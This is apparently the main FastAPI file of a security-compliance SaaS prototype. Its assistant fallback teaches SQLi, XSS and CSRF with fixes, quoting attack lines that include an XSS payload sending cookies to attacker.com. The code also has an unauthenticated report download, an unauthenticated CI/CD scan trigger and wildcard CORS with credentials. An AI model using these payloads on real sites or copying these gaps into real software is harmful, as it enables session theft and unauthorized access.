import os
import datetime
from fastapi import FastAPI, Depends, HTTPException, status, BackgroundTasks
from fastapi.middleware.cors import CORSMiddleware
from fastapi.responses import StreamingResponse
from sqlalchemy.orm import Session
from typing import List, Dict, Any

from .database import get_db, engine, Base
from . import models, schemas, auth
from .scanner.scanner import run_scan_async
from .services.report_gen import generate_pdf_report

# Create tables
Base.metadata.create_all(bind=engine)

app = FastAPI(title="SecureComply AI API")

# Add CORS Middleware
app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)

# ----------------- AUTH ROUTERS -----------------

@app.post("/api/auth/register", response_model=schemas.UserResponse)
def register(user_in: schemas.UserCreate, db: Session = Depends(get_db)):
    db_user = db.query(models.User).filter(models.User.email == user_in.email).first()
    if db_user:
        raise HTTPException(status_code=400, detail="Email already registered")
    
    hashed_pw = auth.get_password_hash(user_in.password)
    user = models.User(
        email=user_in.email,
        hashed_password=hashed_pw,
        full_name=user_in.full_name,
        plan=user_in.plan
    )
    db.add(user)
    db.commit()
    db.refresh(user)
    return user

@app.post("/api/auth/login", response_model=schemas.Token)
def login(login_data: schemas.LoginRequest, db: Session = Depends(get_db)):
    user = db.query(models.User).filter(models.User.email == login_data.email).first()
    if not user or not auth.verify_password(login_data.password, user.hashed_password):
        raise HTTPException(
            status_code=status.HTTP_401_UNAUTHORIZED,
            detail="Incorrect email or password",
            headers={"WWW-Authenticate": "Bearer"},
        )
    access_token = auth.create_access_token(data={"sub": user.email})
    return {"access_token": access_token, "token_type": "bearer", "user": user}

@app.get("/api/auth/me", response_model=schemas.UserResponse)
def read_users_me(current_user: models.User = Depends(auth.get_current_user)):
    return current_user


# ----------------- PROJECT ROUTERS -----------------

@app.get("/api/projects", response_model=List[schemas.ProjectResponse])
def list_projects(db: Session = Depends(get_db), current_user: models.User = Depends(auth.get_current_user)):
    return db.query(models.Project).filter(models.Project.owner_id == current_user.id).all()

@app.post("/api/projects", response_model=schemas.ProjectResponse)
def create_project(project_in: schemas.ProjectCreate, db: Session = Depends(get_db), current_user: models.User = Depends(auth.get_current_user)):
    # Enforce free plan limits (1 website)
    if current_user.plan == "free":
        existing_count = db.query(models.Project).filter(models.Project.owner_id == current_user.id).count()
        if existing_count >= 1:
            raise HTTPException(
                status_code=403,
                detail="Free tier projects are limited to 1 website. Please upgrade to Starter or Professional plan."
            )
            
    project = models.Project(
        name=project_in.name,
        url=project_in.url,
        owner_id=current_user.id
    )
    db.add(project)
    db.commit()
    db.refresh(project)
    
    # Initialize default compliance states
    standards = ["ISO27001", "SOC2", "GDPR", "HIPAA", "PCIDSS"]
    for std in standards:
        # Default checklist status
        default_status = {}
        if std == "GDPR":
            default_status = {
                "Consent obtained for cookies": "pending",
                "Privacy policy clearly visible": "pending",
                "Right to access/delete data provided": "pending",
                "Data storage encryption active": "pending"
            }
        elif std == "SOC2":
            default_status = {
                "Access control list documented": "pending",
                "MFA enforced on admin accounts": "pending",
                "Intrusion detection configured": "pending",
                "Encrypted backups performed daily": "pending"
            }
        else:
            default_status = {
                "Required logs retained for 90 days": "pending",
                "Vulnerability scanning schedule set": "pending",
                "Incident response plan defined": "pending"
            }
            
        comp = models.ComplianceState(
            project_id=project.id,
            standard=std,
            status_json=default_status
        )
        db.add(comp)
    db.commit()
    
    return project

# ----------------- SCAN ROUTERS -----------------

@app.post("/api/scans", response_model=schemas.ScanResponse)
def start_scan(scan_in: schemas.ScanCreate, db: Session = Depends(get_db), current_user: models.User = Depends(auth.get_current_user)):
    project = db.query(models.Project).filter(models.Project.id == scan_in.project_id).first()
    if not project or project.owner_id != current_user.id:
        raise HTTPException(status_code=404, detail="Project not found")

    # Limit scanning frequency for free plan (weekly reports)
    if current_user.plan == "free":
        # Check last scan time
        last_scan = db.query(models.Scan).filter(models.Scan.project_id == project.id).order_by(models.Scan.created_at.desc()).first()
        if last_scan and (datetime.datetime.utcnow() - last_scan.created_at).days < 7:
            raise HTTPException(
                status_code=403,
                detail="Free plans are limited to weekly security reports. Please upgrade to Starter/Professional for daily/unlimited scans."
            )

    scan = models.Scan(project_id=project.id, status="pending")
    db.add(scan)
    db.commit()
    db.refresh(scan)
    
    # Run scan asynchronously in background thread
    run_scan_async(db, scan.id, project.url)
    return scan

@app.get("/api/scans/{project_id}", response_model=List[schemas.ScanResponse])
def get_scans(project_id: int, db: Session = Depends(get_db), current_user: models.User = Depends(auth.get_current_user)):
    project = db.query(models.Project).filter(models.Project.id == project_id).first()
    if not project or project.owner_id != current_user.id:
        raise HTTPException(status_code=404, detail="Project not found")
        
    return db.query(models.Scan).filter(models.Scan.project_id == project_id).order_by(models.Scan.created_at.desc()).all()

@app.get("/api/scans/status/{scan_id}", response_model=schemas.ScanResponse)
def get_scan_status(scan_id: int, db: Session = Depends(get_db), current_user: models.User = Depends(auth.get_current_user)):
    scan = db.query(models.Scan).filter(models.Scan.id == scan_id).first()
    if not scan or scan.project.owner_id != current_user.id:
        raise HTTPException(status_code=404, detail="Scan not found")
    return scan

@app.put("/api/vulnerabilities/{vul_id}", response_model=schemas.VulnerabilityResponse)
def update_vulnerability(vul_id: int, vul_up: schemas.VulnerabilityUpdate, db: Session = Depends(get_db), current_user: models.User = Depends(auth.get_current_user)):
    vul = db.query(models.Vulnerability).filter(models.Vulnerability.id == vul_id).first()
    if not vul or vul.scan.project.owner_id != current_user.id:
        raise HTTPException(status_code=404, detail="Vulnerability not found")
        
    if vul_up.status:
        vul.status = vul_up.status
    if vul_up.assigned_to:
        vul.assigned_to = vul_up.assigned_to
        
    db.commit()
    db.refresh(vul)
    return vul

# ----------------- REPORT ROUTERS -----------------

@app.get("/api/scans/report/{scan_id}")
def download_report(scan_id: int, db: Session = Depends(get_db)):
    # Public report endpoint for download ease (could add auth if desired)
    try:
        pdf_buffer = generate_pdf_report(db, scan_id)
        return StreamingResponse(
            pdf_buffer,
            media_type="application/pdf",
            headers={"Content-Disposition": f"attachment; filename=SecureComply_Report_{scan_id}.pdf"}
        )
    except ValueError as e:
        raise HTTPException(status_code=404, detail=str(e))
    except Exception as e:
        raise HTTPException(status_code=500, detail=f"PDF generation failed: {str(e)}")

# ----------------- COMPLIANCE ROUTERS -----------------

@app.get("/api/compliance/{project_id}", response_model=List[schemas.ComplianceStateResponse])
def get_project_compliance(project_id: int, db: Session = Depends(get_db), current_user: models.User = Depends(auth.get_current_user)):
    project = db.query(models.Project).filter(models.Project.id == project_id).first()
    if not project or project.owner_id != current_user.id:
        raise HTTPException(status_code=404, detail="Project not found")
    return db.query(models.ComplianceState).filter(models.ComplianceState.project_id == project_id).all()

@app.put("/api/compliance/{comp_id}", response_model=schemas.ComplianceStateResponse)
def update_compliance_state(comp_id: int, comp_up: schemas.ComplianceStateUpdate, db: Session = Depends(get_db), current_user: models.User = Depends(auth.get_current_user)):
    comp = db.query(models.ComplianceState).filter(models.ComplianceState.id == comp_id).first()
    if not comp or comp.project.owner_id != current_user.id:
        raise HTTPException(status_code=404, detail="Compliance state not found")
        
    comp.status_json = comp_up.status_json
    db.commit()
    db.refresh(comp)
    return comp

# ----------------- AI ASSISTANT ROUTER -----------------

@app.post("/api/assistant", response_model=schemas.AIAssistantResponse)
def ask_assistant(query: schemas.AIAssistantQuery):
    user_query = query.question.lower()
    
    # Try using Gemini API if key is present
    gemini_key = os.environ.get("GEMINI_API_KEY")
    if gemini_key:
        try:
            import google.generativeai as genai
            genai.configure(api_key=gemini_key)
            model = genai.GenerativeModel('gemini-1.5-flash')
            prompt = f"""You are SecureComply AI, a premium virtual security consultant.
The user is asking a security or compliance question: "{query.question}".
Provide a concise, helpful explanation including:
1. The RISK of this security concept.
2. An ATTACK EXAMPLE.
3. FIX recommendations.
4. A SECURE CODE example in an appropriate programming language.
5. References (like OWASP or standard documentation links).
Format response in Markdown. Keep it clean, professional and structured."""
            response = model.generate_content(prompt)
            return {"answer": response.text}
        except Exception as e:
            # Fall back to simulated response below
            pass

    # Simulated Fallback Knowledge Base (RAG-like mock)
    # This provides a great demo out of the box!
    kb = {
        "sql injection": {
            "title": "SQL Injection (SQLi)",
            "risk": "Allow attackers to execute unauthorized commands in the backend database. This leads to complete data leaks, credentials theft, database tampering, and in some cases, server takeovers.",
            "example": "An attacker types `' OR 1=1 --` into a login form. The backend concatenates this into: `SELECT * FROM users WHERE username = '' OR 1=1 --' AND password = '...'`. The database interprets `1=1` as always true, returning a user record and logging the attacker in without a valid password.",
            "fix": "Never concatenate raw inputs into database commands. Always use parameterized queries (prepared statements), or use safe Object-Relational Mappers (ORMs) like SQLAlchemy, Prisma, or Hibernate.",
            "code": """# INSECURE:
cursor.execute(f"SELECT * FROM users WHERE email = '{user_input}'")

# SECURE (Parameterized):
cursor.execute("SELECT * FROM users WHERE email = %s", (user_input,))""",
            "references": "[OWASP SQL Injection Guide](https://owasp.org/www-community/attacks/SQL_Injection)"
        },
        "xss": {
            "title": "Cross-Site Scripting (XSS)",
            "risk": "Enables attackers to inject malicious client-side scripts (e.g. JavaScript) into web pages viewed by other users. This allows cookie hijacking, session takeover, keylogging, or phishing redirections.",
            "example": "A comments page does not escape input. An attacker comments `<script>fetch('https://attacker.com/steal?cookie=' + document.cookie)</script>`. When others view the comment, their browser runs the script, sending their session cookie to the attacker.",
            "fix": "Sanitize and encode all outputs rendered in the DOM. Use frame escaping, HTTPOnly flags on cookies, Content Security Policies (CSP), and leverage modern frameworks like React that escape interpolation by default.",
            "code": """// INSECURE (React):
<div dangerouslySetInnerHTML={{ __html: userInput }} />

// SECURE (React - default escaping):
<div>{userInput}</div>""",
            "references": "[OWASP Cross-Site Scripting (XSS)](https://owasp.org/www-community/attacks/xss/)"
        },
        "csrf": {
            "title": "Cross-Site Request Forgery (CSRF)",
            "risk": "Forces an authenticated user to execute unwanted actions on a web application in which they're currently authenticated. This can result in password changes, unauthorized purchases, or data modifications.",
            "example": "An attacker creates a malicious page with a hidden image tag: `<img src='http://bank.com/transfer?amount=10000&to=attacker'>`. If a bank customer visits the malicious page while logged into bank.com, the browser automatically sends their session cookie, executing the transfer.",
            "fix": "Use CSRF anti-forgery tokens, implement SameSite attribute on session cookies (SameSite=Strict or Lax), and avoid state-changing requests using GET methods.",
            "code": """# FastAPI CSRF Prevention:
# Use secure, SameSite cookies for sessions:
response.set_cookie(key="session_id", value=session_id, httponly=True, samesite="lax", secure=True)""",
            "references": "[OWASP Cross-Site Request Forgery (CSRF)](https://owasp.org/www-community/attacks/csrf)"
        }
    }

    # Find closest match
    matched = None
    for key in kb:
        if key in user_query:
            matched = kb[key]
            break
            
    if matched:
        ans = f"""### {matched['title']}

**Risk:**
{matched['risk']}

**Attack Example:**
{matched['example']}

**Fix & Recommendation:**
{matched['fix']}

**Secure Code Example:**
```python
{matched['code']}
```

**References:**
- {matched['references']}
"""
    else:
        ans = f"""### General Security Explanation

Thank you for asking about **"{query.question}"**. 

Here is a general recommendation for evaluating security practices:
1. **Least Privilege**: Ensure users, systems, and services only have the access rights they absolutely need to perform their duties.
2. **Defense in Depth**: Implement multiple layers of security controls (e.g., input validation, WAF, secure transport, database parametrization) rather than relying on a single guard.
3. **Continuous Auditing**: Run automated scanning regularly and conduct external penetration tests.

If you have specific questions about common issues like SQL Injection, XSS, CSRF, or exposed secrets, please let me know and I will provide code examples!"""
        
    return {"answer": ans}

# ----------------- TEAM & CI/CD MOCK ROUTERS -----------------

@app.get("/api/team", response_model=List[Dict[str, Any]])
def list_team(current_user: models.User = Depends(auth.get_current_user)):
    # Standard team roster mock
    return [
        {"id": 1, "name": current_user.full_name or current_user.email.split('@')[0], "email": current_user.email, "role": "Owner", "status": "active"},
        {"id": 2, "name": "Jane Smith", "email": "jane@example.com", "role": "Security Engineer", "status": "active"},
        {"id": 3, "name": "Bob Johnson", "email": "bob@example.com", "role": "Developer", "status": "pending"}
    ]

@app.post("/api/team")
def invite_team_member(invite: Dict[str, str], current_user: models.User = Depends(auth.get_current_user)):
    email = invite.get("email")
    role = invite.get("role", "Developer")
    if not email:
        raise HTTPException(status_code=400, detail="Email is required")
    # In a real app we'd save this to a Team table, for this prototype we'll return success
    return {"message": f"Successfully sent invitation to {email} as {role}"}

@app.post("/api/cicd/scan")
def cicd_trigger(payload: Dict[str, Any], db: Session = Depends(get_db)):
    # CI/CD Endpoint (triggered via GitHub Actions)
    # Authenticate with token in headers (simplified for project demo)
    project_id = payload.get("project_id")
    if not project_id:
        raise HTTPException(status_code=400, detail="project_id is required")
        
    project = db.query(models.Project).filter(models.Project.id == project_id).first()
    if not project:
        raise HTTPException(status_code=404, detail="Project not found")
        
    scan = models.Scan(project_id=project.id, status="pending")
    db.add(scan)
    db.commit()
    db.refresh(scan)
    
    run_scan_async(db, scan.id, project.url)
    return {"message": "CI/CD Scan triggered successfully", "scan_id": scan.id, "status": "pending"}
